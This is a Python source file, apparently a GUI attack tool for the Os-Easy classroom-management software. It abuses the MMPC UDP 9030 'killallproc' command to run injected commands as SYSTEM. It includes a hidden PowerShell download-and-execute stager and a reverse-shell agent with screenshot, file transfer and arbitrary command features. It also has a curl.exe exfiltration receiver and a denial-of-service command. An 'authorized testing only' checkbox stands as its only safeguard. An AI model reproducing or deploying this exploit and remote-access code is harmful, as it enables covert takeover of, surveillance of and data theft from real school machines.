#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""9030 远程控制台（授权测试专用）

用途：对**自有/授权**的 Os-Easy 教学系统主机，通过 MMPC 的 UDP 9030
`killallproc` 投放一个 SYSTEM 级 Agent（写入 kill3.bat 后由
CreateProcessW 执行），Agent 反向 TCP 连回本机，提供：

* 远程截图（PNG 回传）
* 文件浏览 / 下载 / 上传 / 新建 / 重命名 / 删除 / 复制粘贴
* 任意命令执行（SYSTEM）
* 常用 9030 快捷命令（探测、启动教师端、关闭学生、守护开关等）

界面：tkinter + ttk，优先 vista 主题，失败自动回退。

兼容性：Python 3.8（无 3.9+ 语法/API），纯标准库。

用法
----
    python mmpc9030_rce_gui.py                  # 图形界面
    python mmpc9030_rce_gui.py --selftest       # 不开窗自检
    python mmpc9030_rce_gui.py --shot out.png   # 启动后自动截图（需 DISPLAY）
    python mmpc9030_rce_gui.py --single-cmd-test --cmd "whoami"   # 9030 单命令闭环自检
    python mmpc9030_rce_gui.py --agent-test      # Agent 协议闭环自检


安全边界
--------
* 高危操作（投放 Agent、9030 高危命令）要求勾选「已获授权」；
* Agent 以 SYSTEM 权限运行，仅可对授权主机使用；
* 所有操作写入日志，可直接导出。
"""

import base64
import io
import json
import os
import queue
import socket
import sys
import tempfile
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

try:
    import tkinter as tk
    from tkinter import filedialog, messagebox, ttk
    TK_OK = True
    TK_ERR = ""
except Exception as _exc:  # pragma: no cover - 无图形环境
    tk = None
    filedialog = None
    messagebox = None
    ttk = None
    TK_OK = False
    TK_ERR = str(_exc)

APP_TITLE = "9030 远程控制台 — 授权测试专用"
UDP_PORT = 9030
MAX_PAYLOAD = 1023
CHUNK = 49152          # 下载分块：48 KiB
UP_CHUNK = 3072        # 上传分块：3 KiB -> base64 4 KiB/行
B64_LINE = 4096

# --------------------------------------------------------------------------- #
# Agent（PowerShell，下载执行；以 MMPC 服务的 SYSTEM 身份运行）
# --------------------------------------------------------------------------- #
AGENT_PS = r'''$ErrorActionPreference = 'SilentlyContinue'
$srv = '%(srv)s'
$port = %(port)d
$client = New-Object Net.Sockets.TcpClient
try { $client.Connect($srv, $port) } catch { exit 1 }
$stream = $client.GetStream()
$reader = New-Object IO.StreamReader($stream, [Text.Encoding]::ASCII)
$writer = New-Object IO.StreamWriter($stream, [Text.Encoding]::ASCII)
$writer.AutoFlush = $true

function B64S([string]$s) { [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes($s)) }
function B64D([string]$s) { [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($s)) }
function Send([string]$line) { $writer.WriteLine($line) }
function SendBlob([string]$tag, [byte[]]$bytes) {
    $b = [Convert]::ToBase64String($bytes)
    Send ($tag + 'B ' + $b.Length)
    $i = 0
    while ($i -lt $b.Length) {
        $n = [Math]::Min(4096, $b.Length - $i)
        Send $b.Substring($i, $n)
        $i += $n
    }
    Send ($tag + 'E')
}

$sid = (Get-Process -Id $PID).SessionId
$hostname = $env:COMPUTERNAME
Send ('HELLO ' + (whoami) + '|' + $sid + '|' + $hostname)

while ($true) {
    $line = $reader.ReadLine()
    if ($line -eq $null) { break }
    if ($line.Trim() -eq '') { continue }
    $sp = $line.Split(' ')
    $c = $sp[0]
    if ($c -eq 'PING') {
        Send ('PONG ' + (Get-Date -Format 'o'))
    } elseif ($c -eq 'INFO') {
        $os = (Get-CimInstance Win32_OperatingSystem).Caption
        Send ('INFO ' + (B64S ((whoami) + '|' + $sid + '|' + $hostname + '|' + $os)))
    } elseif ($c -eq 'PWD') {
        Send ('PWD ' + (B64S ((Get-Location).Path)))
    } elseif ($c -eq 'LS') {
        $path = B64D($sp[1])
        if (-not (Test-Path -LiteralPath $path)) {
            Send 'ERR ' + (B64S ('not found: ' + $path))
        } else {
            $items = @(Get-ChildItem -LiteralPath $path -Force -ErrorAction SilentlyContinue)
            Send ('LSB ' + $items.Count)
            foreach ($it in $items) {
                $t = 'F'; if ($it.PSIsContainer) { $t = 'D' }
                $ticks = 0
                try { $ticks = $it.LastWriteTimeUtc.Ticks } catch { }
                Send ('E ' + (B64S ($it.Name)) + '|' + $it.Length + '|' + $ticks + '|' + $t)
            }
            Send 'LSE'
        }
    } elseif ($c -eq 'GETB') {
        $path = B64D($sp[1]); $off = [int64]$sp[2]; $len = [int]$sp[3]
        try {
            $fs = [IO.File]::Open($path, 'Open', 'Read', 'ReadWrite')
            $fs.Seek($off, 'Begin') | Out-Null
            $buf = New-Object byte[] $len
            $n = $fs.Read($buf, 0, $len)
            $fs.Close()
            $out = New-Object byte[] $n
            [Array]::Copy($buf, $out, $n)
            SendBlob 'DB' $out
        } catch {
            Send 'ERR ' + (B64S ($_.Exception.Message))
        }
    } elseif ($c -eq 'PUTB') {
        $path = B64D($sp[1]); $total = [int64]$sp[2]
        try {
            $fs = [IO.File]::Create($path)
            Send 'READY'
            $got = 0
            while ($true) {
                $l = $reader.ReadLine()
                if ($l -eq 'DONE' -or $l -eq $null) { break }
                try {
                    $buf = [Convert]::FromBase64String($l)
                    $fs.Write($buf, 0, $buf.Length)
                    $got += $buf.Length
                } catch { }
            }
            $fs.Close()
            Send ('PUTOK ' + $got)
        } catch {
            Send 'ERR ' + (B64S ($_.Exception.Message))
        }
    } elseif ($c -eq 'SHOT') {
        try {
            Add-Type -AssemblyName System.Windows.Forms
            Add-Type -AssemblyName System.Drawing
            $r = [Windows.Forms.SystemInformation]::VirtualScreen
            $bmp = New-Object System.Drawing.Bitmap $r.Width, $r.Height
            $g = [System.Drawing.Graphics]::FromImage($bmp)
            $g.CopyFromScreen($r.Left, $r.Top, 0, 0, $bmp.Size)
            $ms = New-Object IO.MemoryStream
            $bmp.Save($ms, [System.Drawing.Imaging.ImageFormat]::Png)
            SendBlob 'SHOT' $ms.ToArray()
            $g.Dispose(); $bmp.Dispose(); $ms.Dispose()
        } catch {
            $m = $_.Exception.Message
            if (-not $m) { $m = $_.Exception.GetType().FullName }
            Send 'ERR ' + (B64S ('shot failed: ' + $m))
        }
    } elseif ($c -eq 'EXEC') {
        $cmd = B64D($sp[1])
        try {
            $out = (& cmd.exe /c $cmd 2>&1 | Out-String)
        } catch {
            $out = $_.Exception.Message
        }
        SendBlob 'XB' ([Text.Encoding]::UTF8.GetBytes($out))
    } elseif ($c -eq 'MKDIR') {
        try { New-Item -ItemType Directory -Path (B64D($sp[1])) -Force | Out-Null; Send 'OK' }
        catch { Send 'ERR ' + (B64S $_.Exception.Message) }
    } elseif ($c -eq 'RM') {
        try { Remove-Item -LiteralPath (B64D($sp[1])) -Recurse -Force; Send 'OK' }
        catch { Send 'ERR ' + (B64S $_.Exception.Message) }
    } elseif ($c -eq 'REN') {
        try { Move-Item -LiteralPath (B64D($sp[1])) -Destination (B64D($sp[2])) -Force; Send 'OK' }
        catch { Send 'ERR ' + (B64S $_.Exception.Message) }
    } elseif ($c -eq 'CP') {
        try { Copy-Item -LiteralPath (B64D($sp[1])) -Destination (B64D($sp[2])) -Recurse -Force; Send 'OK' }
        catch { Send 'ERR ' + (B64S $_.Exception.Message) }
    } elseif ($c -eq 'BYE') {
        break
    }
}
$client.Close()
'''


def build_agent_script(srv, port):
    return (AGENT_PS % {"srv": srv, "port": int(port)}).encode("utf-8")


def build_cmd3(http_host, http_port):
    url = "http://%s:%d/agent.ps1" % (http_host, int(http_port))
    return ("powershell -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass "
            "-Command \"IEX((New-Object Net.WebClient).DownloadString('%s'))\"" % url)


def build_payload(cmd3):
    obj = {"type": "killallproc", "cmd1": "", "cmd3": cmd3}
    return json.dumps(obj, separators=(",", ":"), ensure_ascii=False).encode("utf-8")


EXFIL_PORT = 8080        # 单命令输出回传的本地 HTTP 监听端口


def build_single_cmd3(cmd, http_host=None, http_port=EXFIL_PORT, tag=None,
                      timeout=20, exfil="http"):
    """把一条命令包成写进 kill3.bat 的 cmd3（每次 killallproc 只执行这一条）。

    http 模式：命令输出经 curl.exe POST 回本机接收端（Windows 10 1803+ 自带
    curl.exe，签名系统组件，不起 PowerShell、不下载脚本）。
    none 模式：仅执行，不回收输出。
    """
    cmd = (cmd or "").strip()
    if not cmd:
        raise ValueError("empty command")
    if exfil == "none":
        return cmd + " & exit"
    if not http_host:
        raise ValueError("http exfil needs a host")
    url = "http://%s:%s/out" % (http_host, http_port)
    if tag is not None:
        url += "?t=%s" % tag
    return ('%s 2>&1 | curl.exe -s --max-time %d -H "Content-Type: text/plain" '
            '-X POST --data-binary @- "%s" & exit' % (cmd, int(timeout), url))


def build_single_payload(cmd, http_host=None, http_port=EXFIL_PORT, tag=None,
                         timeout=20, exfil="http"):
    """killallproc JSON（cmd3 = 单条命令），并校验 <=1023 B。"""
    cmd3 = build_single_cmd3(cmd, http_host, http_port, tag, timeout, exfil)
    payload = build_payload(cmd3)
    if len(payload) > MAX_PAYLOAD:
        raise ValueError("单命令载荷 %d B 超过 UDP 9030 上限 %d B，请缩短命令"
                         % (len(payload), MAX_PAYLOAD))
    return payload, cmd3


# --------------------------------------------------------------------------- #
# 单命令输出回传（HTTP POST 接收端）
# --------------------------------------------------------------------------- #
class ExfilHandler(BaseHTTPRequestHandler):
    def _ok(self, body=b"ok"):
        self.send_response(200)
        self.send_header("Content-Type", "text/plain")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_POST(self):  # noqa: N802
        try:
            n = int(self.headers.get("Content-Length", "0") or 0)
        except ValueError:
            n = 0
        body = self.rfile.read(n) if n > 0 else b""
        cb = getattr(self.server, "on_record", None)
        if cb is not None:
            try:
                cb(self.path, self.client_address, body.decode("utf-8", "replace"))
            except Exception:  # noqa: BLE001
                pass
        self._ok()

    def do_GET(self):  # noqa: N802
        self._ok()

    def log_message(self, fmt, *args):
        pass


class ExfilServer(object):
    """接收被控端 curl.exe POST 回来的命令输出。"""

    def __init__(self, host="0.0.0.0", port=EXFIL_PORT, on_record=None):
        self.httpd = ThreadingHTTPServer((host, int(port)), ExfilHandler)
        self.httpd.on_record = on_record
        self.thread = threading.Thread(target=self.httpd.serve_forever, daemon=True)

    def start(self):
        self.thread.start()

    def stop(self):
        try:
            self.httpd.shutdown()
            self.httpd.server_close()
        except Exception:  # noqa: BLE001
            pass



def natural_size(n):
    try:
        n = int(n)
    except (TypeError, ValueError):
        return "-"
    if n < 1024:
        return "%d B" % n
    for unit in ("KB", "MB", "GB", "TB"):
        n /= 1024.0
        if n < 1024:
            return "%.1f %s" % (n, unit)
    return "%.1f PB" % n


def ticks_to_str(ticks):
    try:
        t = int(ticks)
        if t <= 0:
            return "-"
        return time.strftime("%Y-%m-%d %H:%M:%S", time.localtime(t / 10000000.0 - 11644473600))
    except Exception:  # noqa: BLE001
        return "-"


def split_path(path):
    p = (path or "").replace("/", "\\").rstrip("\\")
    if not p:
        return "\\", ""
    idx = p.rfind("\\")
    if idx <= 1:
        return p[:idx + 1] or "\\", p[idx + 1:]
    return p[:idx], p[idx + 1:]


# --------------------------------------------------------------------------- #
# HTTP：分发 agent.ps1
# --------------------------------------------------------------------------- #
class ScriptHandler(BaseHTTPRequestHandler):
    script = b""

    def do_GET(self):  # noqa: N802
        if self.path.startswith("/agent.ps1"):
            self.send_response(200)
            self.send_header("Content-Type", "application/octet-stream")
            self.send_header("Content-Length", str(len(self.script)))
            self.end_headers()
            self.wfile.write(self.script)
        else:
            self.send_response(404)
            self.end_headers()

    def log_message(self, fmt, *args):
        pass


class ScriptServer(object):
    def __init__(self, host, port, script):
        ScriptHandler.script = script
        self.httpd = ThreadingHTTPServer((host, port), ScriptHandler)
        self.thread = threading.Thread(target=self.httpd.serve_forever, daemon=True)

    def start(self):
        self.thread.start()

    def stop(self):
        try:
            self.httpd.shutdown()
        except Exception:  # noqa: BLE001
            pass


# --------------------------------------------------------------------------- #
# Agent 连接（同步请求/应答；所有调用都在后台线程里串行执行）
# --------------------------------------------------------------------------- #
class Agent(object):
    def __init__(self, sock):
        self.sock = sock
        self.sock.settimeout(30.0)
        self.reader = sock.makefile("rb")
        self.lock = threading.Lock()
        self.greeting = ""

    def close(self):
        try:
            self.sock.close()
        except Exception:  # noqa: BLE001
            pass

    # ---- 基础 IO ---------------------------------------------------------
    def _send(self, text):
        self.sock.sendall((text + "\n").encode("ascii"))

    def _line(self):
        data = self.reader.readline()
        if not data:
            raise IOError("agent 已断开")
        return data.decode("utf-8", "replace").rstrip("\r\n")

    def _blob(self, tag, head=None):
        if head is None:
            head = self._line()
        if head.startswith("ERR "):
            raise IOError(base64.b64decode(head[4:]).decode("utf-8", "replace"))
        parts = head.split(" ")
        if len(parts) < 2 or parts[0] != tag + "B":
            raise IOError("非预期应答: %r" % head)
        total = int(parts[1])
        buf = []
        got = 0
        while got < total:
            chunk = self._line()
            buf.append(chunk)
            got += len(chunk)
        end = self._line()
        if end != tag + "E":
            raise IOError("blob 结束标记异常: %r" % end)
        raw = "".join(buf)[:total]
        return base64.b64decode(raw)

    # ---- 协议命令 --------------------------------------------------------
    def info(self):
        self._send("INFO")
        line = self._line()
        if not line.startswith("INFO "):
            raise IOError("INFO 失败: %r" % line)
        txt = base64.b64decode(line[5:]).decode("utf-8", "replace")
        return txt.split("|")

    def pwd(self):
        self._send("PWD")
        line = self._line()
        if not line.startswith("PWD "):
            raise IOError("PWD 失败: %r" % line)
        return base64.b64decode(line[4:]).decode("utf-8", "replace")

    def ls(self, path):
        self._send("LS " + base64.b64encode(path.encode("utf-8")).decode("ascii"))
        line = self._line()
        if line.startswith("ERR "):
            raise IOError(base64.b64decode(line[4:]).decode("utf-8", "replace"))
        if not line.startswith("LSB "):
            raise IOError("LS 失败: %r" % line)
        count = int(line.split(" ", 1)[1])
        entries = []
        for _ in range(count):
            row = self._line()
            if not row.startswith("E "):
                raise IOError("LS 行异常: %r" % row)
            name_b64, size, ticks, typ = row[2:].split("|")
            entries.append({
                "name": base64.b64decode(name_b64).decode("utf-8", "replace"),
                "size": int(size), "ticks": int(ticks), "dir": typ == "D",
            })
        end = self._line()
        if end != "LSE":
            raise IOError("LS 结束异常: %r" % end)
        entries.sort(key=lambda e: (not e["dir"], e["name"].lower()))
        return entries

    def get_chunk(self, path, offset, length):
        self._send("GETB %s %d %d" % (
            base64.b64encode(path.encode("utf-8")).decode("ascii"), offset, length))
        return self._blob("DB", self._line())

    def put_file(self, local_path, remote_path, progress=None):
        size = os.path.getsize(local_path)
        self._send("PUTB %s %d" % (
            base64.b64encode(remote_path.encode("utf-8")).decode("ascii"), size))
        line = self._line()
        if line != "READY":
            if line.startswith("ERR "):
                raise IOError(base64.b64decode(line[4:]).decode("utf-8", "replace"))
            raise IOError("PUTB 未就绪: %r" % line)
        sent = 0
        with open(local_path, "rb") as fh:
            while True:
                chunk = fh.read(UP_CHUNK)
                if not chunk:
                    break
                self._send(base64.b64encode(chunk).decode("ascii"))
                sent += len(chunk)
                if progress:
                    progress(sent, size)
        self._send("DONE")
        line = self._line()
        if not line.startswith("PUTOK "):
            raise IOError("上传失败: %r" % line)
        return int(line.split(" ", 1)[1])

    def shot(self):
        self._send("SHOT")
        line = self._line()
        if line.startswith("ERR "):
            raise IOError(base64.b64decode(line[4:]).decode("utf-8", "replace"))
        head = line.split(" ")
        if len(head) != 2 or head[0] != "SHOTB":
            raise IOError("SHOT 异常: %r" % line)
        total = int(head[1])
        buf = []
        got = 0
        while got < total:
            chunk = self._line()
            buf.append(chunk)
            got += len(chunk)
        end = self._line()
        if end != "SHOTE":
            raise IOError("SHOT 结束异常: %r" % end)
        return base64.b64decode("".join(buf)[:total])

    def exec_cmd(self, cmd):
        self._send("EXEC " + base64.b64encode(cmd.encode("utf-8")).decode("ascii"))
        return self._blob("XB").decode("utf-8", "replace")

    def op(self, name, *paths):
        args = " ".join(base64.b64encode(p.encode("utf-8")).decode("ascii") for p in paths)
        self._send(name + (" " + args if args else ""))
        return self._line()

    def bye(self):
        try:
            self._send("BYE")
        except Exception:  # noqa: BLE001
            pass

    # ---- 下载（分块） ----------------------------------------------------
    def download(self, remote_path, local_path, size, progress=None):
        done = 0
        with open(local_path, "wb") as fh:
            while done < size:
                want = min(CHUNK, size - done)
                data = self.get_chunk(remote_path, done, want)
                if not data:
                    break
                fh.write(data)
                done += len(data)
                if progress:
                    progress(done, size)
        return done


# --------------------------------------------------------------------------- #
# 短命令表（9030 快捷操作）
# --------------------------------------------------------------------------- #
QUICK_9030 = [
    ("desktop-type", {"type": "desktop-type"}, "探测（回包 vdi/non-vdi）", False),
    ("terminal-mac", {"type": "terminal-mac"}, "查询 MAC", False),
    ("daemon", {"type": "daemon"}, "开启守护", True),
    ("quit-daemon", {"type": "quit-daemon"}, "关闭守护", True),
    ("kill-student", {"type": "kill-student"}, "结束学生端", True),
    ("start-teacher", {"type": "start-teacher"}, "启动教师端（写入持久化标志）", True),
    ("quit", {"type": "quit"}, "停止 9030 服务（DoS）", True),
]


def selftest():
    print("mmpc9030_rce_gui selftest")
    print("python: %s" % sys.version.replace("\n", " "))
    bad = 0
    script = build_agent_script("192.168.1.50", 4444)
    cmd3 = build_cmd3("192.168.1.50", 8080)
    payload = build_payload(cmd3)
    s_payload, s_cmd3 = build_single_payload("whoami", "192.168.1.50", 8080, tag=7)
    s_payload_none, s_cmd3_none = build_single_payload("whoami", exfil="none")
    records = []
    srv = ExfilServer("127.0.0.1", 0, lambda path, peer, body: records.append((path, body)))
    srv.start()
    try:
        import urllib.request
        ep = srv.httpd.server_address[1]
        req = urllib.request.Request("http://127.0.0.1:%d/out?t=7" % ep,
                                     data=b"OE-SELFTEST\n", method="POST")
        urllib.request.urlopen(req, timeout=5).read()
        for _ in range(50):
            if records:
                break
            time.sleep(0.05)
    finally:
        srv.stop()
    checks = [
        ("agent script contains HELLO", b"Send ('HELLO '" in script),
        ("agent script contains PUTB", b"PUTB" in script),
        ("cmd3 download url", "192.168.1.50:8080/agent.ps1" in cmd3),
        ("payload <= 1023", len(payload) <= MAX_PAYLOAD),
        ("payload has type killallproc", b'"type":"killallproc"' in payload),
        ("single cmd3 uses curl.exe", "curl.exe" in s_cmd3 and "& exit" in s_cmd3),
        ("single cmd3 none variant", s_cmd3_none == "whoami & exit"),
        ("single payload <= 1023", len(s_payload) <= MAX_PAYLOAD),
        ("single payload tag url", "?t=7" in s_cmd3),
        ("exfil server roundtrip", bool(records) and records[0][0].startswith("/out")
         and records[0][1].startswith("OE-SELFTEST")),
    ]
    for name, ok in checks:
        print("  [%s] %s" % ("ok  " if ok else "FAIL", name))
        if not ok:
            bad += 1
    print("  payload bytes: %d" % len(payload))
    print("  natural_size: %s" % natural_size(1234567))
    print("  ticks_to_str: %s" % ticks_to_str(133000000000000000))
    print("RESULT: %s" % ("OK" if bad == 0 else "%d failure(s)" % bad))
    return 0 if bad == 0 else 1


# --------------------------------------------------------------------------- #
# GUI
# --------------------------------------------------------------------------- #
class App(object):
    def __init__(self, root, shot="", shot_state=""):
        self.root = root
        self.shot = shot or ""
        self.shot_state = shot_state or ""
        self.agent = None            # SYSTEM Agent（killallproc）
        self.user_agent = None       # 用户会话 Agent（multi-config，用于真实桌面截图）
        self.httpd = None
        self.listener = None
        self.listen_stop = False
        self.events = queue.Queue()
        self.ui_queue = queue.Queue()
        self.remote_path = ""
        self.remote_entries = []
        self.clipboard = None
        self.last_shot = None
        self.status = tk.StringVar(value="未连接")
        self.agent_info = tk.StringVar(value="Agent: -")
        self.path_var = tk.StringVar(value="\\")
        self.auth = tk.BooleanVar(value=False)
        self.exfil = None            # 单命令输出接收端
        self._single_tag = 0

        self._build_style()
        self._build_ui()
        self._apply_shot()
        self.root.after(120, self._pump)
        if self.shot:
            self.root.after(1500, self._grab_shot)

    # ---- 样式 ------------------------------------------------------------
    def _build_style(self):
        self.root.title(APP_TITLE)
        self.root.geometry("1280x900")
        self.style = ttk.Style()
        for name in ("vista", "winnative", "clam", "alt", "default"):
            if name in self.style.theme_names():
                try:
                    self.style.theme_use(name)
                except Exception:  # noqa: BLE001
                    continue
                break
        try:
            self.style.configure("Status.TLabel", padding=(6, 2))
        except Exception:  # noqa: BLE001
            pass

    # ---- 布局 ------------------------------------------------------------
    def _build_ui(self):
        outer = ttk.Panedwindow(self.root, orient=tk.HORIZONTAL)
        outer.pack(fill=tk.BOTH, expand=True, padx=6, pady=6)

        left = ttk.Frame(outer, width=430)
        right = ttk.Frame(outer)
        outer.add(left, weight=0)
        outer.add(right, weight=1)

        self._build_left(left)
        self._build_right(right)

        bar = ttk.Frame(self.root)
        bar.pack(fill=tk.X, side=tk.BOTTOM)
        ttk.Label(bar, textvariable=self.status, style="Status.TLabel").pack(side=tk.LEFT)
        ttk.Label(bar, textvariable=self.agent_info, style="Status.TLabel").pack(side=tk.LEFT, padx=12)
        ttk.Button(bar, text="清空日志", command=self._clear_log).pack(side=tk.RIGHT, padx=4)
        ttk.Button(bar, text="导出日志", command=self._save_log).pack(side=tk.RIGHT)

    def _build_left(self, parent):
        conn = ttk.LabelFrame(parent, text="控制端 / MMPC")
        conn.pack(fill=tk.X, padx=2, pady=4)
        grid = ttk.Frame(conn)
        grid.pack(fill=tk.X, padx=6, pady=6)
        self.var_mmpc = tk.StringVar(value="127.0.0.1")
        self.var_udp = tk.StringVar(value=str(UDP_PORT))
        self.var_srv = tk.StringVar(value=self._guess_ip())
        self.var_port = tk.StringVar(value="4444")
        self.var_port_user = tk.StringVar(value="4445")
        self.var_http = tk.StringVar(value="8080")
        rows = [
            ("目标 MMPC IP", self.var_mmpc),
            ("UDP 端口", self.var_udp),
            ("回连地址（Agent 连接本机）", self.var_srv),
            ("回连端口（SYSTEM）", self.var_port),
            ("回连端口（用户会话/截图）", self.var_port_user),
            ("HTTP 分发端口", self.var_http),
        ]
        for i, (label, var) in enumerate(rows):
            ttk.Label(grid, text=label).grid(row=i, column=0, sticky="w", pady=1)
            ttk.Entry(grid, textvariable=var, width=20).grid(row=i, column=1, sticky="we", padx=4)
        grid.columnconfigure(1, weight=1)

        row = ttk.Frame(conn)
        row.pack(fill=tk.X, padx=6, pady=(0, 6))
        ttk.Button(row, text="检测 9030", command=self.on_detect).pack(side=tk.LEFT)
        ttk.Button(row, text="投放 Agent 并监听", command=self.on_start_agent).pack(side=tk.LEFT, padx=4)
        ttk.Button(row, text="投放截图 Agent", command=self.on_start_user_agent).pack(side=tk.LEFT)
        ttk.Button(row, text="断开", command=self.on_disconnect).pack(side=tk.LEFT, padx=4)

        self.chk_auth = ttk.Checkbutton(
            parent, text="我确认：仅对已获授权的主机操作", variable=self.auth)
        self.chk_auth.pack(fill=tk.X, padx=8, pady=(0, 4))

        quick = ttk.LabelFrame(parent, text="常用 9030 快捷命令")
        quick.pack(fill=tk.X, padx=2, pady=4)
        qgrid = ttk.Frame(quick)
        qgrid.pack(fill=tk.X, padx=6, pady=6)
        for i, (name, obj, hint, risky) in enumerate(QUICK_9030):
            b = ttk.Button(qgrid, text=hint,
                           command=lambda n=name, o=obj, h=hint, r=risky: self.on_quick(n, o, h, r))
            b.grid(row=i, column=0, sticky="we", padx=2, pady=1)
        qgrid.columnconfigure(0, weight=1)

        ops = ttk.LabelFrame(parent, text="Agent 常用操作")
        ops.pack(fill=tk.X, padx=2, pady=4)
        ttk.Button(ops, text="远程截图", command=self.on_shot).pack(fill=tk.X, padx=6, pady=3)
        ttk.Button(ops, text="刷新远程目录", command=self.on_refresh).pack(fill=tk.X, padx=6, pady=3)
        cmdrow = ttk.Frame(ops)
        cmdrow.pack(fill=tk.X, padx=6, pady=3)
        self.var_exec = tk.StringVar(value="whoami")
        ttk.Entry(cmdrow, textvariable=self.var_exec).pack(side=tk.LEFT, fill=tk.X, expand=True)
        ttk.Button(cmdrow, text="执行", command=self.on_exec).pack(side=tk.LEFT, padx=3)

        ttk.Label(parent, text="提示：SYSTEM Agent 由 MMPC 写入 kill3.bat 执行（全盘读写）；\n"
                               "真实桌面截图需「投放截图 Agent」——它经 multi-config 以登录用户\n"
                               "身份在 winsta0\\default 运行，可抓取用户桌面。",
                  foreground="#555", justify=tk.LEFT).pack(fill=tk.X, padx=8, pady=(6, 0))

    def _build_right(self, parent):
        nb = ttk.Notebook(parent)
        nb.pack(fill=tk.BOTH, expand=True)
        self.nb = nb

        # --- 文件管理 ---
        files = ttk.Frame(nb)
        nb.add(files, text="文件管理")
        bar = ttk.Frame(files)
        bar.pack(fill=tk.X, padx=4, pady=4)
        ttk.Button(bar, text="↑ 上级", command=self.on_up).pack(side=tk.LEFT)
        ttk.Button(bar, text="刷新", command=self.on_refresh).pack(side=tk.LEFT, padx=3)
        ttk.Label(bar, text="路径：").pack(side=tk.LEFT, padx=(8, 0))
        ttk.Entry(bar, textvariable=self.path_var).pack(side=tk.LEFT, fill=tk.X, expand=True, padx=3)
        ttk.Button(bar, text="转到", command=self.on_goto).pack(side=tk.LEFT)

        fbar2 = ttk.Frame(files)
        fbar2.pack(side=tk.BOTTOM, fill=tk.X, padx=4, pady=(0, 4))
        for text, fn in (
            ("删除", self.on_delete),
            ("复制", self.on_copy),
            ("粘贴到此处", self.on_paste),
            ("刷新", self.on_refresh),
        ):
            ttk.Button(fbar2, text=text, command=fn).pack(side=tk.LEFT, padx=2)

        fbar = ttk.Frame(files)
        fbar.pack(side=tk.BOTTOM, fill=tk.X, padx=4, pady=(0, 2))
        for text, fn in (
            ("下载到本机", self.on_download),
            ("上传本机文件", self.on_upload),
            ("新建文件夹", self.on_mkdir),
            ("重命名", self.on_rename),
        ):
            ttk.Button(fbar, text=text, command=fn).pack(side=tk.LEFT, padx=2)

        mid = ttk.Frame(files)
        mid.pack(fill=tk.BOTH, expand=True, padx=4, pady=4)
        cols = ("name", "size", "mtime", "type")
        self.tree = ttk.Treeview(mid, columns=cols, show="headings", selectmode="browse")
        for c, t, w in (("name", "名称", 380), ("size", "大小", 100),
                        ("mtime", "修改时间", 150), ("type", "类型", 70)):
            self.tree.heading(c, text=t)
            self.tree.column(c, width=w, minwidth=60,
                             anchor="w" if c == "name" else "center")
        vsb = ttk.Scrollbar(mid, orient="vertical", command=self.tree.yview)
        self.tree.configure(yscrollcommand=vsb.set)
        vsb.pack(side=tk.RIGHT, fill=tk.Y)
        self.tree.pack(side=tk.LEFT, fill=tk.BOTH, expand=True)
        self.tree.bind("<Double-1>", lambda _e: self.on_open_selected())

        # --- 远程截图 ---
        shot = ttk.Frame(nb)
        nb.add(shot, text="远程截图")
        sbar = ttk.Frame(shot)
        sbar.pack(fill=tk.X, padx=6, pady=6)
        ttk.Button(sbar, text="立即截图", command=self.on_shot).pack(side=tk.LEFT)
        ttk.Button(sbar, text="保存为 PNG", command=self.on_save_shot).pack(side=tk.LEFT, padx=4)
        self.shot_info = tk.StringVar(value="（尚未截图）")
        ttk.Label(sbar, textvariable=self.shot_info).pack(side=tk.LEFT, padx=8)
        self.canvas = tk.Canvas(shot, background="#202020", highlightthickness=0)
        self.canvas.pack(fill=tk.BOTH, expand=True, padx=6, pady=(0, 6))
        self._shot_img = None
        self.canvas.bind("<Configure>", lambda _e: self._redraw_shot())

        # --- 传输 ---
        tr = ttk.Frame(nb)
        nb.add(tr, text="传输日志")
        self.transfer_log = tk.Text(tr, height=10, wrap="none")
        tv = ttk.Scrollbar(tr, orient="vertical", command=self.transfer_log.yview)
        self.transfer_log.configure(yscrollcommand=tv.set)
        self.transfer_log.pack(side=tk.LEFT, fill=tk.BOTH, expand=True, padx=(4, 0), pady=4)
        tv.pack(side=tk.LEFT, fill=tk.Y, pady=4)

        # --- 命令执行 ---
        ex = ttk.Frame(nb)
        nb.add(ex, text="命令执行")
        self.exec_out = tk.Text(ex, height=10, wrap="word")
        ev = ttk.Scrollbar(ex, orient="vertical", command=self.exec_out.yview)
        self.exec_out.configure(yscrollcommand=ev.set)
        self.exec_out.pack(fill=tk.BOTH, expand=True, padx=(4, 0), pady=4)
        ev.pack(side=tk.LEFT, fill=tk.Y, pady=4)


        # --- 单命令（killallproc 每次只执行一条，无脚本/无 Agent） ---
        single = ttk.Frame(nb)
        nb.add(single, text="单命令 (9030)")
        srow = ttk.Frame(single)
        srow.pack(fill=tk.X, padx=6, pady=(6, 2))
        ttk.Label(srow, text="命令：").pack(side=tk.LEFT)
        self.var_single = tk.StringVar(value="whoami /priv")
        ttk.Entry(srow, textvariable=self.var_single).pack(side=tk.LEFT, fill=tk.X,
                                                           expand=True, padx=3)
        ttk.Button(srow, text="发送", command=self.on_single_send).pack(side=tk.LEFT)

        srow2 = ttk.Frame(single)
        srow2.pack(fill=tk.X, padx=6, pady=2)
        ttk.Label(srow2, text="回传：").pack(side=tk.LEFT)
        self.var_exfil_mode = tk.StringVar(value="http")
        ttk.Combobox(srow2, textvariable=self.var_exfil_mode, values=("http", "none"),
                     width=6, state="readonly").pack(side=tk.LEFT, padx=3)
        ttk.Label(srow2, text="接收端口：").pack(side=tk.LEFT, padx=(10, 0))
        self.var_exfil_port = tk.StringVar(value=str(EXFIL_PORT))
        ttk.Entry(srow2, textvariable=self.var_exfil_port, width=7).pack(side=tk.LEFT, padx=3)
        self.btn_exfil = ttk.Button(srow2, text="启动接收", command=self.on_exfil_toggle)
        self.btn_exfil.pack(side=tk.LEFT, padx=(10, 4))
        self.exfil_state = tk.StringVar(value="接收未启动")
        ttk.Label(srow2, textvariable=self.exfil_state).pack(side=tk.LEFT, padx=6)

        brow = ttk.Frame(single)
        brow.pack(fill=tk.X, padx=6, pady=(6, 2))
        ttk.Label(brow, text="批量（每行一条，逐条下发）：").pack(side=tk.LEFT)
        ttk.Button(brow, text="逐条发送", command=self.on_single_batch).pack(side=tk.LEFT, padx=6)

        body = ttk.Frame(single)
        body.pack(fill=tk.BOTH, expand=True, padx=6, pady=(0, 4))
